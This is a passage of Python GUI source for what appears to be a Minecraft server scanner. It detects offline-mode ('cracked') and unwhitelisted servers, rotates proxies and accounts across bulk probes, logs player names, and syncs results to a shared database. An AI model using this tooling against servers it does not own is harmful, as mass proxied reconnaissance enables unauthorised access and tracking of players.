                                   self._scan_phase_progress(
                                       job, d, t, lp, f"Checking cracked: {d}/{t}"))
                    run_cracked_verifier_async(entries, handle_cracked_update, progress_cb=handle_cracked_progress)

                if check_whitelist and alive():
                    with lock:
                        entries = list(whitelist_entries)
                    if not entries:
                        go_idle()

                    def handle_update(entry, result, message):
                        if whitelist_job != self._whitelist_job_id:
                            return
                        label = whitelist_result_label(result, message)
                        ip = entry.get("ip")
                        cracked = bool(entry.get("offline_accepted"))

                        def ui():
                            self._update_scan_row_whitelist(ip, label)
                            if cracked:
                                self._update_scan_row_cracked(ip, "Yes")

                        self.after(0, ui)

                    def handle_progress(done, total):
                        if whitelist_job != self._whitelist_job_id:
                            return
                        self.after(0, lambda d=done, t=total:
                                   self._scan_phase_progress(
                                       job, d, t, True, f"Checking whitelist: {d}/{t}"))
                    run_whitelist_verifier_async(entries, account, handle_update, progress_cb=handle_progress)
            except Exception as exc:
                message = str(exc)
                go_idle()
                say(f"Scan failed: {message}")

        threading.Thread(target=work, daemon=True).start()

    def copy_selected(self):
        rows = self._selected_rows()
        if not rows:
            q_info(self, "Network Scan", "Select one or more rows.")
            return
        try:
            QApplication.clipboard().setText("\n".join(row[0] for row in rows))
        except Exception:
            pass
        self.set_status(f"Copied {len(rows)} IP(s).")

    def ignore_selected(self):
        rows = self._selected_rows()
        if not rows:
            q_info(self, "Network Scan", "Select one or more rows.")
            return
        reason = ask_reason_with_whitelist(self, "Reason", "Why ignore? (optional)")
        if reason is None:
            return
        for row in rows:
            add_to_ignore(row[0], reason or "")
        self.set_status(f"Added {len(rows)} to ignore.txt.")

    def save_selected(self):
        rows = self._selected_rows()
        if not rows:
            q_info(self, "Network Scan", "Select one or more rows.")
            return
        reason = q_ask_string(self, "Reason", "Why save? (optional)")
        for row in rows:
            add_to_saved(row[0], reason or "")
        self.set_status(f"Added {len(rows)} to saved.txt.")

    def add_selected_to_monitor(self):
        rows = self._selected_rows()
        if not rows:
            q_info(self, "Network Scan", "Select one or more rows.")
            return
        added, invalid, duplicates = add_ips_to_monitor_list([row[0] for row in rows])
        self.set_status(format_monitor_feedback(added, invalid, duplicates))


# ===== Qt port section: qt_proxy (PySide6, 1:1 behavior) =====
"""PySide6 port of ProxyTab (scanner.py:5317-5696). 1:1 logic, widget calls translated."""

import os
import threading

from PySide6.QtWidgets import (
    QWidget, QVBoxLayout, QHBoxLayout, QPushButton, QLabel,
    QLineEdit, QPlainTextEdit, QCheckBox, QRadioButton, QComboBox,
    QGroupBox, QButtonGroup,
)




class ProxyTab(QWidget, QtBaseMixin):
    """
    Proxy manager + bulk whitelist scanner.
      - Paste proxies as 'ip:port' (HTTP) or 'ip:port:user:pass' (SOCKS5).
      - Test each proxy, save the list to proxies.json.
      - Run a bulk whitelist scan that cycles accounts AND proxies in parallel.
    """

    def __init__(self, parent=None):
        super().__init__(parent)
        self.proxies = []
        self.servers = []          # list[str] ip:port
        self._bulk_job = 0
        self._current_bulk = None
        self._build_ui()
        self.refresh()

    def _build_ui(self):
        root = QVBoxLayout(self)

        bar = QHBoxLayout()
        root.addLayout(bar)
        btn_import_text = QPushButton("Import from Text")
        btn_import_text.clicked.connect(self.import_text)
        bar.addWidget(btn_import_text)
        btn_import_file = QPushButton("Import from File")
        btn_import_file.clicked.connect(self.import_file)
        bar.addWidget(btn_import_file)
        btn_save = QPushButton("Save")
        btn_save.clicked.connect(self.save)
        bar.addWidget(btn_save)
        btn_test_all = QPushButton("Test All")
        btn_test_all.clicked.connect(self.test_all)
        bar.addWidget(btn_test_all)
        btn_test_selected = QPushButton("Test Selected")
        btn_test_selected.clicked.connect(self.test_selected)
        bar.addWidget(btn_test_selected)
        btn_clear = QPushButton("Clear")
        btn_clear.clicked.connect(self.clear)
        bar.addWidget(btn_clear)
        btn_reload = QPushButton("Reload")
        btn_reload.clicked.connect(self.refresh)
        bar.addWidget(btn_reload)
        self.use_proxy_mode = QCheckBox("Use proxies for all whitelist scans")
        self.use_proxy_mode.setChecked(whitelist_proxy_mode())
        self.use_proxy_mode.toggled.connect(self._toggle_proxy_mode)
        bar.addWidget(self.use_proxy_mode)
        bar.addStretch(1)

        paste_label = QLabel("Paste proxies, one per line. 'ip:port' = HTTP, 'ip:port:user:pass' = SOCKS5:")
        root.addWidget(paste_label)
        self.paste_text = QPlainTextEdit()
        self.paste_text.setFixedHeight(90)
        root.addWidget(self.paste_text)

        cols = ("host", "port", "type", "user", "status", "message")
        self.tree = ResultTable(self, columns=list(cols), headers=[c.upper() for c in cols])
        root.addWidget(self.tree)

        # --- Bulk whitelist scan ---
        scan = QGroupBox("Bulk Whitelist Scan  (cycles accounts + proxies in parallel)")
        root.addWidget(scan)
        scan_layout = QVBoxLayout(scan)

        row = QHBoxLayout()
        scan_layout.addLayout(row)
        row.addWidget(QLabel("Server list (.txt):"))
        self.server_file = QLineEdit()
        self.server_file.setMinimumWidth(300)
        row.addWidget(self.server_file)
        btn_browse = QPushButton("Browse")
        btn_browse.clicked.connect(self._pick_server_file)
        row.addWidget(btn_browse)
        btn_load = QPushButton("Load")
        btn_load.clicked.connect(self._load_server_list)
        row.addWidget(btn_load)
        row.addWidget(QLabel("  Loaded: "))
        self.server_count_label = QLabel("0")
        self.server_count_label.setMinimumWidth(40)
        row.addWidget(self.server_count_label)
        row.addStretch(1)

        row2 = QHBoxLayout()
        scan_layout.addLayout(row2)
        row2.addWidget(QLabel("Workers (0 = auto / per working proxy):"))
        self.workers_edit = QLineEdit("0")
        self.workers_edit.setMaximumWidth(60)
        row2.addWidget(self.workers_edit)
        btn_start = QPushButton("Start Scan")
        btn_start.clicked.connect(self.start_bulk_scan)
        row2.addWidget(btn_start)
        btn_stop = QPushButton("Stop")
        btn_stop.clicked.connect(self.stop_bulk_scan)
        row2.addWidget(btn_stop)
        btn_export = QPushButton("Export Results")
        btn_export.clicked.connect(self.export_bulk_results)
        row2.addWidget(btn_export)
        row2.addStretch(1)

        row3 = QHBoxLayout()
        scan_layout.addLayout(row3)
        row3.addWidget(QLabel("Initial scan via:"))
        self.realip_radio = QRadioButton("My IP")
        self.realip_radio.setChecked(True)
        row3.addWidget(self.realip_radio)
        self.single_radio = QRadioButton("Single proxy")
        row3.addWidget(self.single_radio)
        self._initial_proxy_group = QButtonGroup(self)
        self._initial_proxy_group.addButton(self.realip_radio)
        self._initial_proxy_group.addButton(self.single_radio)
        self.initial_proxy_choice = QComboBox()
        self.initial_proxy_choice.setEditable(False)
        self.initial_proxy_choice.setMinimumWidth(200)
        row3.addWidget(self.initial_proxy_choice)
        row3.addWidget(QLabel("  (status scan finds live servers, then whitelist scan uses the proxies)"))
        row3.addStretch(1)

        self.scan_status_label = QLabel("Load a server list to begin.")
        self.scan_status_label.setWordWrap(True)
        scan_layout.addWidget(self.scan_status_label)

        res_cols = ("ip", "result", "detail", "account", "proxy")
        self.res_tree = ResultTable(self, columns=list(res_cols), headers=[c.upper() for c in res_cols])
        scan_layout.addWidget(self.res_tree)

        self.status_label = QLabel("Ready.")
        root.addWidget(self.status_label)

    # QtBaseMixin is assumed to provide after() / set_status(); keep local
    # status label in sync for the translated StringVar calls.
    def set_status(self, msg):
        try:
            super().set_status(msg)  # type: ignore[attr-defined]
        except Exception:
            pass
        try:
            self.status_label.setText(msg)
        except Exception:
            pass

    def _initial_mode(self):
        return "single" if self.single_radio.isChecked() else "realip"

    # ---- proxy list management ----
    def refresh(self):
        self.proxies = load_proxies()
        self.tree.delete(*self.tree.get_children())
        for p in self.proxies:
            status = "Working" if p.get("working") is True else ("Failed" if p.get("working") is False else "-")
            self.tree.insert(
                "",
                "end",
                values=(
                    p.get("host", ""),
                    p.get("port", ""),
                    p.get("type", ""),
                    p.get("user", ""),
                    status,
                    p.get("message", "")
                )
            )
        working = sum(1 for p in self.proxies if p.get("working") is True)
        self.set_status(f"{len(self.proxies)} proxy(ies) loaded. {working} working.")
        choices = [proxy_display(p) for p in self.proxies]
        current = self.initial_proxy_choice.currentText()
        self.initial_proxy_choice.clear()
        if choices:
            self.initial_proxy_choice.addItems(choices)
            if not current:
                self.initial_proxy_choice.setCurrentIndex(0)
            else:
                idx = self.initial_proxy_choice.findText(current)
                self.initial_proxy_choice.setCurrentIndex(idx if idx >= 0 else 0)

    def _toggle_proxy_mode(self):
        enabled = self.use_proxy_mode.isChecked()
        set_whitelist_proxy_mode(enabled)
        if enabled:
            self.set_status("Proxy mode ON: all whitelist scans cycle proxies + all accounts.")
        else:
            self.set_status("Proxy mode OFF: whitelist scans use a single account directly.")

    def import_text(self):
        text = self.paste_text.toPlainText()
        added = 0
        seen = {(p.get("host"), p.get("port")) for p in self.proxies}
        for line in text.splitlines():
            p = parse_proxy_line(line)
            if p and (p["host"], p["port"]) not in seen:
                seen.add((p["host"], p["port"]))
                self.proxies.append(p)
                added += 1
        save_proxies(self.proxies)
        self.refresh()
        self.set_status(f"Imported {added} new proxy(ies).")
        self.paste_text.clear()

    def import_file(self):
        path = q_ask_open("Import proxies", "Text (*.txt);;All files (*.*)")
        if not path:
            return
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                text = f.read()
        except Exception as exc:
            q_error("Proxies", f"Could not read file: {exc}")
            return
        added = 0
        seen = {(p.get("host"), p.get("port")) for p in self.proxies}
        for line in text.splitlines():
            p = parse_proxy_line(line)
            if p and (p["host"], p["port"]) not in seen:
                seen.add((p["host"], p["port"]))
                self.proxies.append(p)
                added += 1
        save_proxies(self.proxies)
        self.refresh()
        self.set_status(f"Imported {added} new proxy(ies) from file.")

    def save(self):
        save_proxies(self.proxies)
        self.set_status("Proxies saved to proxies.json.")

    def clear(self):
        self.proxies = []
        save_proxies(self.proxies)
        self.refresh()

    def test_all(self):
        if not self.proxies:
            q_info("Proxies", "No proxies loaded.")
            return
        self.set_status(f"Testing {len(self.proxies)} proxy(ies) in parallel...")

        def on_progress(done, total):
            if done >= total:
                self.after(150, self.refresh)
                self.after(0, lambda d=done: self.set_status(f"Proxy test complete: {d}/{total} tested."))
            else:
                self.after(0, lambda d=done, t=total: self.set_status(f"Testing proxies: {d}/{t}"))
        probe_proxies_async(self.proxies, lambda p, ok, msg: None, progress_cb=on_progress)

    def test_selected(self):
        selected = set(self.tree.selection())
        if not selected:
            q_info("Proxies", "Select one or more proxies first.")
            return
        targets = [p for iid, p in zip(self.tree.get_children(), self.proxies) if iid in selected]
        if not targets:
            return
        self.set_status(f"Testing {len(targets)} selected proxy(ies) in parallel...")

        def on_progress(done, total):
            if done >= total:
                self.after(150, self.refresh)
                self.after(0, lambda d=done: self.set_status(f"Selected proxy test complete: {d}/{total} tested."))
            else:
                self.after(0, lambda d=done, t=total: self.set_status(f"Testing selected proxies: {d}/{t}"))
        probe_proxies_async(targets, lambda p, ok, msg: None, progress_cb=on_progress)

    # ---- bulk whitelist scan ----
    def _pick_server_file(self):
        path = q_ask_open("Pick server list", "Text (*.txt);;All files (*.*)")
        if path:
            self.server_file.setText(path)
            self._load_server_list()

    def _load_server_list(self):
        path = self.server_file.text().strip()
        if not path:
            q_info("Bulk Whitelist", "Pick a server list file first.")
            return
        try:
            self.servers = read_servers(path)
        except Exception as exc:
            q_error("Bulk Whitelist", f"Could not read server list: {exc}")
            return
        self.server_count_label.setText(str(len(self.servers)))
        self.scan_status_label.setText(f"Loaded {len(self.servers)} server(s) from {os.path.basename(path)}.")

    def start_bulk_scan(self):
        if not self.servers:
            q_info("Bulk Whitelist", "Load a server list first.")
            return
        # Use all proxies that aren't known-dead. No need to pre-test the list —
        # dead proxies simply fail per-probe and are skipped as workers.
        proxies = [p for p in self.proxies if p.get("working") is not False]
        if not proxies:
            q_info("Bulk Whitelist", "No proxies loaded. Add some in the Proxies tab first.")
            return
        accounts = get_all_mc_accounts()
        # Cracked servers need no account (offline probe, no Mojang auth), so
        # allow the scan with zero accounts; online-mode hits will report it.
        try:
            workers = int(self.workers_edit.text().strip() or "0")
        except ValueError:
            workers = 0
        job = self._bulk_job + 1
        self._bulk_job = job
        self.res_tree.delete(*self.res_tree.get_children())
        self._current_bulk = {"job": job, "accounts": accounts, "proxies": proxies, "workers": workers}

        # Stage 1: initial status scan (real IP, or optionally a single proxy) to
        # find live hosts before spending proxies + account auth on whitelist probes.
        initial_proxy = None
        if self._initial_mode() == "single":
            chosen = self.initial_proxy_choice.currentText()
            for p in proxies:
                if proxy_display(p) == chosen:
                    initial_proxy = p
                    break
        via = proxy_display(initial_proxy) if initial_proxy else "your IP"
        self.scan_status_label.setText(f"Initial scan of {len(self.servers)} server(s) via {via}...")

        live = []
        live_lock = threading.Lock()

        def on_init_result(server, result):
            if job != self._bulk_job:
                return
            if result:
                with live_lock:
                    live.append({"ip": result["ip"], "protocol": result.get("protocol"), "version": result.get("version", "")})

        def on_init_progress(done, total):
            if job != self._bulk_job:
                return
            if done >= total:
                self.after(0, lambda: self._start_whitelist_stage(job, list(live)))
            else:
                self.after(0, lambda d=done, t=total, n=len(live): self.scan_status_label.setText(
                    f"Initial scan: {d}/{t} (found {n} live)..."))

        run_status_scan_async(self.servers, on_init_result, progress_cb=on_init_progress, proxy=initial_proxy)

    def _start_whitelist_stage(self, job, entries):
        """Stage 2: run the parallel whitelist scan only on live servers."""
        if job != self._bulk_job:
            return
        if not entries:
            self.scan_status_label.setText("Initial scan found no live servers.")
            return
        bulk = self._current_bulk
        accounts = bulk["accounts"]
        proxies = bulk["proxies"]
        workers = bulk["workers"]
        self.scan_status_label.setText(
            f"Initial scan done: {len(entries)} live. Whitelist scan through {len(proxies)} proxy(ies)..."
        )

        def on_update(entry, result, message, account, proxy):
            if job != self._bulk_job:
                return
            ip = entry.get("ip", "")
            label = whitelist_result_label(result, message)
            acc_name = (account or {}).get("name", "")
            proxy_str = proxy_display(proxy) if proxy else "-"
            self.after(0, lambda: self.res_tree.insert(
                "", "end",
                values=(ip, label, display_text(message or "", 160), acc_name, proxy_str)
            ))

        def on_progress(done, total):
            if job != self._bulk_job:
                return
            if done >= total:
                self.after(0, lambda: self.scan_status_label.setText(
                    f"Bulk whitelist scan complete: {done}/{total} live servers. Export below."
                ))
            else:
                self.after(0, lambda d=done, t=total: self.scan_status_label.setText(
                    f"Whitelist scan: {d}/{t} of {len(entries)} live servers"))

        run_bulk_whitelist_verifier_async(entries, accounts, proxies, on_update, progress_cb=on_progress, workers=workers)

    def stop_bulk_scan(self):
        self._bulk_job += 1
        self.scan_status_label.setText("Bulk scan stopped.")

    def export_bulk_results(self):
        whitelisted = []
        not_whitelisted = []
        for item in self.res_tree.get_children():
            vals = self.res_tree.item(item, "values")
            if len(vals) < 2:
                continue
            ip, label = vals[0], vals[1]
            if label.lower().startswith("whitelisted"):
                whitelisted.append(ip)
            elif label.lower().startswith("not whitelisted"):
                not_whitelisted.append(ip)
        if not (whitelisted or not_whitelisted):
            q_info("Bulk Whitelist", "No results to export yet.")
            return
        path = q_ask_save("Export bulk whitelist results", "bulk_whitelist_results.txt", "Text (*.txt)")
        if not path:
            return
        try:
            with open(path, "w", encoding="utf-8") as f:
                f.write("# Whitelisted\n")
                f.write("\n".join(whitelisted) + "\n")
                f.write("# Not Whitelisted\n")
                f.write("\n".join(not_whitelisted) + "\n")
            self.scan_status_label.setText(f"Exported {len(whitelisted)} whitelisted / {len(not_whitelisted)} not-whitelisted.")
        except Exception as exc:
            q_error("Bulk Whitelist", f"Export failed: {exc}")


# ===== Qt port section: qt_servers (PySide6, 1:1 behavior) =====
"""PySide6 port of ServersTab (scanner.py lines 5737-6349).

1:1 translation of the Tk ``ServersTab`` (``FullAppGUI`` is ported by a
separate worker and is intentionally NOT included here).

Widget translation map (logic unchanged):
  - ttk.Frame + grid/pack          -> QWidget + QVBoxLayout/QHBoxLayout
  - tk.PanedWindow (vertical)      -> QSplitter(Qt.Vertical)
  - ttk.Treeview                   -> ResultTable (qt_helpers, Treeview-API
                                     compatible: insert/delete/get_children/
                                     selection/item/selection_set/
                                     selection_remove/focus/see)
  - BooleanVar/Checkbutton         -> QCheckBox (+ isChecked/setChecked)
  - StringVar/Combobox (editable)  -> QComboBox editable (+ currentText)
  - StringVar/Entry                -> QLineEdit (+ text)
  - StringVar/Label                -> QLabel (+ setText)
  - messagebox/simpledialog/filedialog -> q_info/q_error/q_ask_string/
                                     q_ask_open/q_ask_save (qt_helpers)
  - ask_reason_with_whitelist      -> qt_helpers.ask_reason_with_whitelist
  - clipboard_clear/append         -> QApplication.clipboard().setText
  - self.after                     -> QtBaseMixin.after (unchanged call sites)

Backend references (scan helpers, ignore/saved lists, monitor list,
whitelist/cracked verifiers, formatting/parsing utils) are imported
as-is from ``scanner``.
"""

import os
import threading

from PySide6.QtCore import Qt
from PySide6.QtWidgets import (
    QAbstractItemView,
    QApplication,
    QCheckBox,
    QComboBox,
    QFrame,
    QHBoxLayout,
    QLabel,
    QLineEdit,
    QPushButton,
    QSplitter,
    QVBoxLayout,
    QWidget,
)




class ServersTab(QWidget, QtBaseMixin):
    """History of every server ever seen (sqlite servers.db).

    Replaces the old primitive .txt-loader Servers tab. Rows are added
    automatically by every scan via record_server_result() — no manual step.
    Shows first discovery + last seen dates, re-scan, and list actions.
    """

    COLS = ("ip", "motd", "players", "version", "cracked", "whitelist",
            "online_names", "seen_names", "notes", "first_seen", "last_seen",
            "status", "times_seen")

    def __init__(self, parent=None):
        super().__init__(parent)
        self._entries = []  # list[dict] from query_server_db
        self._refresh_pending = False
        self.show_offline = False  # offline servers are hidden by default
        self._sync_note = ""   # last shared-DB sync summary, kept in the status
        self._op_note = ""     # last rescan/recheck summary, kept in the status
        self._op_active = False  # a rescan/recheck is running (ticks own the status)
        self._op_progress = ""   # latest "done/total" text, kept across refreshes
        self._build_ui()
        register_server_db_tab(self)
        self.refresh_from_db()

    # ---- UI ----
    def _build_ui(self):
        root = QVBoxLayout(self)

        bar = QHBoxLayout()
        root.addLayout(bar)
        bar.addWidget(QLabel("Search:"))
        self.search_edit = QLineEdit()
        self.search_edit.setPlaceholderText("ip / motd / version / player substring")
        self.search_edit.setMinimumWidth(260)
        self.search_edit.returnPressed.connect(self.refresh_from_db)
        bar.addWidget(self.search_edit)
        btn_search = QPushButton("Search")
        btn_search.clicked.connect(self.refresh_from_db)
        bar.addWidget(btn_search)
        self.show_offline_check = QCheckBox("Show offline")
        self.show_offline_check.setChecked(self.show_offline)
        self.show_offline_check.toggled.connect(self._set_show_offline)
        bar.addWidget(self.show_offline_check)
        btn_refresh = QPushButton("Refresh")
        btn_refresh.clicked.connect(self.refresh_from_db)
        bar.addWidget(btn_refresh)
        btn_rescan = QPushButton("Rescan Selected")
        btn_rescan.clicked.connect(self.rescan_selected)
        bar.addWidget(btn_rescan)
        btn_wl = QPushButton("Recheck Whitelist")
        btn_wl.clicked.connect(self.recheck_whitelist_selected)
        bar.addWidget(btn_wl)
        bar.addStretch(1)
        self.count_label = QLabel("")
        bar.addWidget(self.count_label)

        # ---- shared network DB row: paste URL + token once, then Sync DB ----
        netbar = QHBoxLayout()
        root.addLayout(netbar)
        netbar.addWidget(QLabel("Shared DB:"))
        self.netdb_url_edit = QLineEdit()
        self.netdb_url_edit.setPlaceholderText("http://host:8777")
        self.netdb_url_edit.setMinimumWidth(200)
        netbar.addWidget(self.netdb_url_edit, 2)
        self.netdb_token_edit = QLineEdit()
        self.netdb_token_edit.setPlaceholderText("paste shared token")
        try:
            self.netdb_token_edit.setEchoMode(QLineEdit.Password)
        except Exception:
            pass
        self.netdb_token_edit.setMinimumWidth(180)
        netbar.addWidget(self.netdb_token_edit, 2)
        self.netdb_sync_btn = QPushButton("Sync DB")
        self.netdb_sync_btn.setToolTip(
            "Upload this client's new sightings and notes, download other "
            "clients' servers/notes, and refresh last-seen dates both ways.")
        self.netdb_sync_btn.clicked.connect(self.sync_netdb)
        netbar.addWidget(self.netdb_sync_btn)
        try:
            cfg = netdb_load_config()
            if cfg.get("url"):
                self.netdb_url_edit.setText(cfg["url"])
            if cfg.get("token"):
                self.netdb_token_edit.setText(cfg["token"])
            if cfg.get("last_sync"):
                self.netdb_sync_btn.setToolTip(
                    "Last sync: " + format_db_timestamp(cfg["last_sync"])
                    + ". Upload new sightings and notes, download other clients' "
                    "servers/notes, refresh last-seen dates both ways.")
        except Exception:
            pass

        self.tree = ResultTable(self, columns=list(self.COLS))
        self.tree.setHorizontalHeaderLabels([c.upper() for c in self.COLS])
        widths = {"ip": 170, "motd": 260, "players": 90, "version": 120,
                  "cracked": 75, "whitelist": 180, "online_names": 200,
                  "seen_names": 200, "notes": 70,
                  "first_seen": 165, "last_seen": 165, "status": 80,
                  "times_seen": 90}
        for i, c in enumerate(self.COLS):
            self.tree.setColumnWidth(i, widths.get(c, 150))
        self.tree.setSortingEnabled(True)
        try:
            make_table_sortable(self.tree, {
                "ip": _ip_key,
                "motd": lambda v: str(v).lower(),
                "players": _players_key,
                "version": _version_key,
                "cracked": lambda v: cracked_display(v).lower(),
                "whitelist": lambda v: str(v).lower(),
                "online_names": lambda v: str(v).lower(),
                "seen_names": lambda v: str(v).lower(),
                "notes": lambda v: int(str(v)) if str(v).isdigit() else 0,
                "first_seen": _timestamp_display_key,
                "last_seen": _timestamp_display_key,
                "status": lambda v: 1 if str(v).lower() == "online" else 0,
                "times_seen": lambda v: int(str(v)) if str(v).isdigit() else -1,
            })
        except Exception:
            pass
        root.addWidget(self.tree, 1)

        footer = QHBoxLayout()
        root.addLayout(footer)
        for label, slot in (
            ("Copy IP(s)", self.copy_selected),
            ("Add to Saved", self.save_selected),
            ("Add to Ignore", self.ignore_selected),
            ("Add to Monitor", self.monitor_selected),
            ("Notes…", self.notes_selected),
            ("Delete", self.delete_selected),
            ("Export…", self.export_all),
        ):
            b = QPushButton(label)
            b.clicked.connect(slot)
            footer.addWidget(b)
        footer.addStretch(1)
        self.progress_bar = QProgressBar()
        self.progress_bar.setMinimumWidth(130)
        self.progress_bar.setMaximumWidth(200)
        self.progress_bar.setRange(0, 100)
        self.progress_bar.setValue(0)
        self.progress_bar.setVisible(False)
        footer.addWidget(self.progress_bar)
        self.status_label = QLabel("Ready.")
        root.addWidget(self.status_label)

    def _progress_set(self, done, total):
        """Determinate bar tick (worker threads must marshal via after())."""
        try:
            total = int(total)
            if total <= 0:
                self.progress_bar.setRange(0, 0)
            else:
                done = max(0, min(int(done), total))
                self.progress_bar.setRange(0, total)
                self.progress_bar.setValue(done)
            self.progress_bar.setVisible(True)
        except Exception:
            pass

    def _progress_idle(self):
        try:
            self.progress_bar.setRange(0, 100)
            self.progress_bar.setValue(0)
            self.progress_bar.setVisible(False)
        except Exception:
            pass

    def set_status(self, msg):
        self.status_label.setText(msg)

    # ---- data ----
    def request_refresh(self):
        if self._refresh_pending:
            return
        self._refresh_pending = True
        try:
            self.after(0, self.refresh_from_db)
        except Exception:
            self._refresh_pending = False

    def _set_show_offline(self, checked):
        self.show_offline = bool(checked)
        self._apply_status_column_visibility()
        self.refresh_from_db()

    def _apply_status_column_visibility(self):
        try:
            index = self.COLS.index("status")
            self.tree.setColumnHidden(index, not self.show_offline)
        except Exception:
            pass

    def refresh_from_db(self):
        self._refresh_pending = False
        q = ""
        try:
            q = (self.search_edit.text() or "").strip()
        except Exception:
            pass

        include_offline = bool(self.show_offline)

        def work(query=q, include_offline=include_offline):
            try:
                entries = query_server_db(query,
                                          include_offline=include_offline)
            except Exception as exc:
                err = str(exc)
                self.after(0, lambda err=err: self.set_status(f"DB load failed: {err}"))
                return
            self.after(0, lambda: self._populate(entries))

        threading.Thread(target=work, daemon=True).start()
        self.set_status("Loading server history…")

    def _populate(self, entries):
        self._entries = entries
        self._apply_status_column_visibility()
        try:
            note_counts = query_notes_counts()
        except Exception:
            note_counts = {}
        for iid in list(self.tree.get_children()):
            self.tree.delete(iid)
        for e in entries:
            try:
                online = max(0, min(int(e.get("players_online", 0) or 0),
                                     MAX_COUNTED_PLAYERS))
            except Exception:
                online = 0
            try:
                maximum = max(0, min(int(e.get("max_players", 0) or 0),
                                     MAX_COUNTED_PLAYERS))
            except Exception:
                maximum = 0
            players = f"{online}/{maximum}"
            try:
                online_names = ", ".join(
                    display_text(n, PLAYER_NAME_MAX_LEN)
                    for n in _decode_player_list(e.get("players_now"))) or "-"
            except Exception:
                online_names = "-"
            try:
                seen_names = ", ".join(
                    display_text(n, PLAYER_NAME_MAX_LEN)
                    for n in _decode_player_list(e.get("players_ever"))) or "-"
            except Exception:
                seen_names = "-"
            self.tree.insert("", "end", values=(
                e.get("ip_port", ""),
                display_text(e.get("motd", ""), MAX_MOTD_CHARS),
                players,
                display_text(e.get("version", ""), MAX_VERSION_CHARS),
                cracked_display(e.get("cracked", "")),
                display_text(e.get("whitelist", ""), 200),
                online_names,
                seen_names,
                str(note_counts.get(e.get("ip_port", ""), "") or ""),
                format_db_timestamp(e.get("first_seen", 0)),
                format_db_timestamp(e.get("last_seen", 0)),
                "Online" if int(e.get("online", 1) or 0) else "Offline",
                display_text(e.get("times_seen", 1), 20),
            ))
        try:
            self.count_label.setText(f"{len(entries)} server(s)")
        except Exception:
            pass
        status = f"Tracking {len(entries)} server(s) in servers.db."
        if self._sync_note:
            status += " | " + self._sync_note
        if self._op_note:
            status += " | " + self._op_note
        if self._op_active and self._op_progress:
            status += " | " + self._op_progress
        self.set_status(status)

    # ---- selection helpers ----
    def _selected_ips(self):
        ips = []
        for iid in self.tree.selection():
            vals = self.tree.item(iid, "values")
            if vals:
                ips.append(vals[0])
        return list(dict.fromkeys(ips))

    def copy_selected(self):
        sel = self._selected_ips()
        if not sel:
            q_info(self, "Info", "Select one or more.")
            return
        QApplication.clipboard().setText("\n".join(sel))
        self.set_status(f"Copied {len(sel)} IP(s).")

    def save_selected(self):
        sel = self._selected_ips()
        if not sel:
            q_info(self, "Info", "Select one or more.")
            return
        reason = q_ask_string(self, "Reason", "Why save? (optional)")
        for ip in sel:
            add_to_saved(ip, reason or "")
        self.set_status(f"Added {len(sel)} to saved.txt.")

    def ignore_selected(self):
        sel = self._selected_ips()
        if not sel:
            q_info(self, "Info", "Select one or more.")
            return
        reason = ask_reason_with_whitelist(self, "Reason", "Why ignore? (optional)")
        if reason is None:
            self.set_status("Ignore cancelled.")
            return
        for ip in sel:
            add_to_ignore(ip, reason or "")
        self.set_status(f"Added {len(sel)} to ignore.txt.")

    def monitor_selected(self):
        sel = self._selected_ips()
        if not sel:
            q_info(self, "Info", "Select one or more.")
            return
        added, invalid, duplicates = add_ips_to_monitor_list(sel)
        self.set_status(format_monitor_feedback(added, invalid, duplicates))

    def notes_selected(self):
        sel = self._selected_ips()
        if len(sel) != 1:
            q_info(self, "Notes", "Select exactly one server row.")
            return
        self.open_notes_dialog(sel[0])

    def open_notes_dialog(self, ip_port):
        """View/add/delete notes for one server. Notes are write-once."""
        dialog = QDialog(self)
        dialog.setWindowTitle(f"Notes — {ip_port}")
        dialog.resize(760, 520)
        layout = QVBoxLayout(dialog)
        table = QTableWidget(0, 2, dialog)
        table.setHorizontalHeaderLabels(["Added", "Note"])
        table.setColumnWidth(0, 170)
        table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        table.setSelectionBehavior(QAbstractItemView.SelectRows)
        table.setSelectionMode(QAbstractItemView.SingleSelection)
        layout.addWidget(table, 3)
        preview = QPlainTextEdit(dialog)
        preview.setReadOnly(True)
        preview.setMinimumHeight(110)
        layout.addWidget(preview, 2)
        input_box = QPlainTextEdit(dialog)
        input_box.setPlaceholderText("Write a new note (notes cannot be edited once saved)…")
        input_box.setMaximumHeight(100)
        layout.addWidget(input_box)
        buttons = QHBoxLayout()
        layout.addLayout(buttons)
        add_btn = QPushButton("Add Note")
        delete_btn = QPushButton("Delete Selected")
        close_btn = QPushButton("Close")
        buttons.addWidget(add_btn)
        buttons.addWidget(delete_btn)
        buttons.addStretch(1)
        buttons.addWidget(close_btn)

        notes_by_id = {}

        def refresh():
            try:
                notes = query_server_notes(ip_port)
            except Exception as exc:
                q_error(dialog, "Notes", f"Could not load notes:\n{exc}")
                notes = []
            notes_by_id.clear()
            table.setRowCount(0)
            for note in notes:
                note_id = str(note.get("id", ""))
                notes_by_id[note_id] = note
                row = table.rowCount()
                table.insertRow(row)
                item = QTableWidgetItem(
                    format_db_timestamp(note.get("created_at", 0)))
                item.setData(Qt.UserRole, note_id)
                table.setItem(row, 0, item)
                table.setItem(row, 1, QTableWidgetItem(
                    display_text(note.get("text", ""), 500)))
            preview.clear()
            delete_btn.setEnabled(bool(notes))

        def on_select():
            row = table.currentRow()
            if row < 0:
                preview.clear()
                return
            item = table.item(row, 0)
            note = notes_by_id.get(str(item.data(Qt.UserRole))) if item else None
            preview.setPlainText(
                display_multiline(note.get("text", "")) if note else "")

        def add_note():
            body = input_box.toPlainText()
            if not body.strip():
                q_info(dialog, "Notes", "Write something first.")
                return
            try:
                add_server_note(ip_port, body)
            except Exception as exc:
                q_error(dialog, "Notes", f"Could not add note:\n{exc}")
                return
            input_box.clear()
            refresh()
            self.request_refresh()

        def delete_note():
            row = table.currentRow()
            if row < 0:
                q_info(dialog, "Notes", "Select a note first.")
                return
            item = table.item(row, 0)
            note_id = str(item.data(Qt.UserRole)) if item else ""
            if not note_id:
                return
            answer = QMessageBox.question(
                dialog, "Delete Note",
                "Delete this note for everyone on the next sync?",
                QMessageBox.Yes | QMessageBox.No, QMessageBox.No)
            if answer != QMessageBox.Yes:
                return
            try:
                delete_server_note(note_id)
            except Exception as exc:
                q_error(dialog, "Notes", f"Could not delete note:\n{exc}")
                return
            refresh()
            self.request_refresh()

        add_btn.clicked.connect(add_note)
        delete_btn.clicked.connect(delete_note)
        close_btn.clicked.connect(dialog.accept)
        table.itemSelectionChanged.connect(on_select)
        refresh()
        dialog.exec()

    def delete_selected(self):
        sel = self._selected_ips()
        if not sel:
